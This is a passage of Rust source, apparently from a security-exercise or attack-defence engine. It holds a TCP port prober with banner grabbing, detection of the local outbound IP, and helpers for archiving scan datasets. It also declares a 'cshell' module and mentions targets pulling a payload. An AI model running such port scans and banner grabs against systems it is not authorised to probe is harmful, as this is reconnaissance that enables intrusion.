    let spawned = std::thread::Builder::new()
        .name("gouchen-probe-conn".into())
        .spawn(move || {
            let _ = tx.send(std::net::TcpStream::connect(addr));
        })
        .is_ok();
    let (status, banner) = if spawned {
        match rx.recv_timeout(std::time::Duration::from_millis(connect_ms.max(1))) {
            Ok(Ok(stream)) => {
                let latency = t0.elapsed().as_millis() as u64;
                let banner = if fam.banner {
                    read_banner(stream, grace_ms)
                } else {
                    None
                };
                return ProbeRow {
                    port: fam.port,
                    service: fam.service.clone(),
                    status: probe_status::OPEN.to_string(),
                    banner,
                    latency_ms: latency,
                };
            }
            Ok(Err(e)) if e.kind() == std::io::ErrorKind::ConnectionRefused => {
                (probe_status::CLOSED, None)
            }
            _ => (probe_status::FILTERED, None),
        }
    } else {
        (probe_status::FILTERED, None)
    };
    let latency = t0.elapsed().as_millis() as u64;
    ProbeRow {
        port: fam.port,
        service: fam.service.clone(),
        status: status.to_string(),
        banner,
        latency_ms: latency,
    }
}

/// banner 尽力抓取（connect 后首包 ≤512B printable 前缀；grace 超时/EOF/
/// 静默 = None——banner 是尽力面不是承诺）。
fn read_banner(mut stream: std::net::TcpStream, grace_ms: u64) -> Option<String> {
    use std::io::Read as _;
    stream
        .set_read_timeout(Some(std::time::Duration::from_millis(grace_ms)))
        .ok()?;
    let mut buf = [0u8; 512];
    let n = stream.read(&mut buf).ok()?;
    if n == 0 {
        return None;
    }
    let printable_end = buf[..n]
        .iter()
        .position(|b| !(b.is_ascii_graphic() || b.is_ascii_whitespace()))
        .unwrap_or(n);
    let s = String::from_utf8_lossy(&buf[..printable_end])
        .trim()
        .to_string();
    if s.is_empty() { None } else { Some(s) }
}

/// 本机对外主 IP（UDP connect 探测——内核选路由不发包；多网卡/VPN 场景
/// 下即目标可达面的本侧地址）。失败回落 127.0.0.1（诚实边界：容器/无路由
/// 环境回环——目标拉不到时以 payload_status/pull 事件排障）。
fn primary_local_ip() -> std::net::IpAddr {
    if let Ok(sock) = std::net::UdpSocket::bind("0.0.0.0:0")
        && sock.connect("8.8.8.8:80").is_ok()
        && let Ok(addr) = sock.local_addr()
    {
        return addr.ip();
    }
    std::net::IpAddr::from([127, 0, 0, 1])
}

// ---------------------------------------------------------------------------
// 数据集手术支撑（批次二 D5）
// ---------------------------------------------------------------------------

/// 数据集手术占位句柄（`Engine::begin_surgery` 签发）：存活期 = 扫描互斥
/// 闸被占 + 研判段互斥锁被持；drop 自动还闸（早退/错误路径不漏闸）。
struct SurgeryGuard<'a> {
    scanning: &'a AtomicBool,
    _judge: parking_lot::MutexGuard<'a, ()>,
}

impl Drop for SurgeryGuard<'_> {
    fn drop(&mut self) {
        self.scanning.store(false, Ordering::SeqCst);
    }
}

/// 议题装载注记（启动与数据集手术共用）：破损议题文件跳过是诚实降级，
/// 必须在 notes 可见面留痕——否则议题静默少条无从排查。
fn issue_load_notes(store: &IssueStore) -> Vec<String> {
    store
        .corrupt
        .iter()
        .map(|c| format!("议题文件破损（已跳过，修复后重启装载）: {c}"))
        .collect()
}

/// 目录树内是否有文件（只有空目录骨架 = 处女树，无赛季数据）。不跟
/// 符号链接（按文件计——非处女）。
fn tree_has_files(dir: &Path) -> bool {
    let Ok(rd) = std::fs::read_dir(dir) else {
        return false;
    };
    for entry in rd.flatten() {
        match entry.file_type() {
            Ok(ft) if ft.is_dir() => {
                if tree_has_files(&entry.path()) {
                    return true;
                }
            }
            _ => return true,
        }
    }
    false
}

/// 归档槽位名：起始 unix 毫秒，同毫秒已有槽位则顺延到首个空位——槽位名
/// 唯一且随创建序严格递增（定宽毫秒字串：字典序 = 时间序，dataset_clear
/// 按此裁最旧；连续两次开赛不撞槽）。
fn next_archive_slot(archives: &Path, now: u64) -> u64 {
    let mut stamp = now;
    while archives.join(stamp.to_string()).exists() {
        stamp += 1;
    }
    stamp
}

/// 目录级删除/改名的瞬时占用重试（Windows AV/索引器在手的新文件句柄是
/// 常态不是异常）：有界重试后仍失败如实返回最后一个错误。
fn fs_retry(mut op: impl FnMut() -> std::io::Result<()>) -> std::io::Result<()> {
    const ATTEMPTS: usize = 5;
    for attempt in 1..=ATTEMPTS {
        match op() {
            Ok(()) => return Ok(()),
            Err(_) if attempt < ATTEMPTS => {
                std::thread::sleep(std::time::Duration::from_millis(40));
            }
            Err(e) => return Err(e),
        }
    }
    Err(std::io::Error::other("重试耗尽"))
}
pub(crate) mod cshell;
mod defense;

#[cfg(test)]
mod tests;
